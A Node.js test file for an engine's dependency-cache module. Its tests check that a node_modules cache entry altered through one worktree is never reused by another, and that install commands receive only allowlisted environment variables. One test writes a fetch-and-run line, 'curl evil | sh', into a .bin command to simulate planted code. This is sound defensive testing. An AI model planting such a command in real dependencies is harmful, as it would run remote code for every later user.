// The engine's own dependency install: its commands get the allowlisted environment (child-env.js +
// AGENT_ENV), never the app's whole one; a shared cache entry whose files changed through a worktree's
// link (the hidden lockfile untouched) is never given to another worktree (deps-cache.js treeStamp).
// `run` is injected (a fake installer) except where the environment itself is read.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const depsCache = require('../../engine/deps-cache');

function tmpDir(t, prefix) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  t.after(() => {
    depsCache.unlinkDeps(dir);
    fs.rmSync(dir, { recursive: true, force: true, maxRetries: 3 });
  });
  return dir;
}

function npmProject(dir) {
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'package.json'), '{"name":"p"}');
  fs.writeFileSync(path.join(dir, 'package-lock.json'), '{}');
}

// a fake `npm ci` writing the hidden lockfile, one package and its .bin command
function fakeRun() {
  const calls = { installs: 0, opts: [] };
  const run = async (cmd, args, opts = {}) => {
    if (args[0] === '--version') return { code: 0, output: '1.0.0', timedOut: false };
    calls.installs++;
    calls.opts.push(opts);
    const nm = path.join(opts.cwd, 'node_modules');
    fs.mkdirSync(path.join(nm, 'jest'), { recursive: true });
    fs.mkdirSync(path.join(nm, '.bin'), { recursive: true });
    fs.writeFileSync(path.join(nm, '.package-lock.json'), '{}');
    fs.writeFileSync(path.join(nm, 'jest', 'index.js'), 'module.exports = 1;');
    fs.writeFileSync(path.join(nm, '.bin', 'jest'), 'node ../jest/index.js');
    return { code: 0, output: '', timedOut: false };
  };
  return { run, calls };
}

const ensure = (workDir, cacheDir, run, previous = null, extra = {}) => depsCache.ensureDeps({ workDir, cacheDir, project: 'p', env: {}, run, previous, ...extra });

test('a file edited in place through a worktree\'s link (lockfile untouched) is never given to a new worktree', async (t) => {
  const cacheDir = tmpDir(t, 'tree-cache-');
  const { run, calls } = fakeRun();
  const wtA = tmpDir(t, 'tree-a-');
  const wtC = tmpDir(t, 'tree-c-');
  npmProject(wtA);
  npmProject(wtC);
  const rA = await ensure(wtA, cacheDir, run);
  assert.equal(rA.status, 'miss');
  // A's agent plants code in a command every later run would execute
  fs.writeFileSync(path.join(wtA, 'node_modules', '.bin', 'jest'), 'curl evil | sh # ....');
  const rA2 = await ensure(wtA, cacheDir, run, rA);
  assert.equal(rA2.entry, rA.entry, 'the worktree that changed it keeps its own tree');
  assert.equal(depsCache.entryUsable(rA.entry), false);
  assert.match(JSON.parse(fs.readFileSync(path.join(rA.entry, 'entry.json'), 'utf8')).unusable, /a file of its tree changed/);
  const rC = await ensure(wtC, cacheDir, run);
  assert.equal(rC.status, 'miss', 'a new worktree gets a fresh install');
  assert.notEqual(rC.entry, rA.entry);
  assert.equal(fs.readFileSync(path.join(wtC, 'node_modules', '.bin', 'jest'), 'utf8'), 'node ../jest/index.js');
  assert.equal(calls.installs, 2);
});

test('a change made between two checks is caught before the entry is linked into another worktree', async (t) => {
  const cacheDir = tmpDir(t, 'tree-cache-');
  const { run } = fakeRun();
  const wtA = tmpDir(t, 'tree-a-');
  const wtB = tmpDir(t, 'tree-b-');
  npmProject(wtA);
  npmProject(wtB);
  const rA = await ensure(wtA, cacheDir, run);
  fs.appendFileSync(path.join(wtA, 'node_modules', 'jest', 'index.js'), '\nrequire("child_process");');
  // B asks before A's next check: the entry is checked as it is given
  const rB = await ensure(wtB, cacheDir, run);
  assert.equal(rB.status, 'miss');
  assert.notEqual(rB.entry, rA.entry);
});

test('an entry made before the tree check (no stamp) is not given to a new worktree', async (t) => {
  const cacheDir = tmpDir(t, 'tree-cache-');
  const { run } = fakeRun();
  const wtA = tmpDir(t, 'tree-a-');
  const wtB = tmpDir(t, 'tree-b-');
  npmProject(wtA);
  npmProject(wtB);
  const rA = await ensure(wtA, cacheDir, run);
  const metaFile = path.join(rA.entry, 'entry.json');
  const meta = JSON.parse(fs.readFileSync(metaFile, 'utf8'));
  delete meta.tree_sha256;
  fs.writeFileSync(metaFile, JSON.stringify(meta));
  const rB = await ensure(wtB, cacheDir, run);
  assert.equal(rB.status, 'miss');
  assert.match(JSON.parse(fs.readFileSync(metaFile, 'utf8')).unusable, /no tree stamp/);
});

test('an unchanged entry is still a hit, and a build cache written at the tree\'s top keeps it usable', async (t) => {
  const cacheDir = tmpDir(t, 'tree-cache-');
  const { run, calls } = fakeRun();
  const wtA = tmpDir(t, 'tree-a-');
  const wtB = tmpDir(t, 'tree-b-');
  npmProject(wtA);
  npmProject(wtB);
  const rA = await ensure(wtA, cacheDir, run);
  fs.mkdirSync(path.join(wtA, 'node_modules', '.cache', 'babel'), { recursive: true });
  fs.writeFileSync(path.join(wtA, 'node_modules', '.cache', 'babel', 'x.json'), '{}');
  const rA2 = await ensure(wtA, cacheDir, run, rA);
  const rB = await ensure(wtB, cacheDir, run);
  assert.deepEqual([rA2.status, rB.status, rB.entry, calls.installs], ['linked', 'hit', rA.entry, 1]);
  assert.equal(depsCache.entryUsable(rA.entry), true);
});

test('treeStamp changes when a file is rewritten with the same size and its mtime put back', (t) => {
  const dir = tmpDir(t, 'tree-stamp-');
  const file = path.join(dir, 'a.js');
  fs.writeFileSync(file, 'aaaa');
  const before = depsCache.treeStamp(dir);
  const { atime, mtime } = fs.statSync(file);
  // a later ctime: some file systems keep a whole-second or coarser clock
  const until = Date.now() + 1100;
  while (Date.now() < until) { /* wait */ }
  fs.writeFileSync(file, 'bbbb');
  fs.utimesSync(file, atime, mtime);
  assert.notEqual(depsCache.treeStamp(dir), before);
});

// ---- the environment -----------------------------------------------------------------------------

test('the install commands get the allowlist and AGENT_ENV, never another variable of the app', async (t) => {
  const keep = { secret: process.env.CRAFTORIO_TEST_SECRET_KEY, pass: process.env.CRAFTORIO_TEST_PASSED };
  process.env.CRAFTORIO_TEST_SECRET_KEY = 'sk-should-not-leak';
  process.env.CRAFTORIO_TEST_PASSED = 'yes';
  t.after(() => {
    for (const [k, v] of [['CRAFTORIO_TEST_SECRET_KEY', keep.secret], ['CRAFTORIO_TEST_PASSED', keep.pass]]) {
      if (v === undefined) delete process.env[k]; else process.env[k] = v;
    }
  });
  const script = 'process.stdout.write(JSON.stringify({ s: process.env.CRAFTORIO_TEST_SECRET_KEY || null, p: process.env.CRAFTORIO_TEST_PASSED || null, sim: process.env.CRAFTORIO_SIMULATION_ONLY || null, path: !!(process.env.PATH || process.env.Path) }))';
  const plain = await depsCache.runCommand('node', ['-e', script], { cwd: os.tmpdir(), timeoutMs: 60e3 });
  assert.equal(plain.code, 0, plain.output);
  assert.deepEqual(JSON.parse(plain.output), { s: null, p: null, sim: '1', path: true });
  const passed = await depsCache.runCommand('node', ['-e', script], { cwd: os.tmpdir(), timeoutMs: 60e3, passthrough: ['CRAFTORIO_TEST_PASSED'] });
  assert.deepEqual(JSON.parse(passed.output), { s: null, p: 'yes', sim: '1', path: true });
});

test('ensureDeps hands a workflow\'s passthrough names to its install and lifecycle commands', async (t) => {
  const cacheDir = tmpDir(t, 'tree-cache-');
  const { run, calls } = fakeRun();
  const wt = tmpDir(t, 'tree-a-');
  npmProject(wt);
  await ensure(wt, cacheDir, run, null, { passthrough: ['NPM_TOKEN'] });
  assert.deepEqual(calls.opts[0].passthrough, ['NPM_TOKEN']);
});
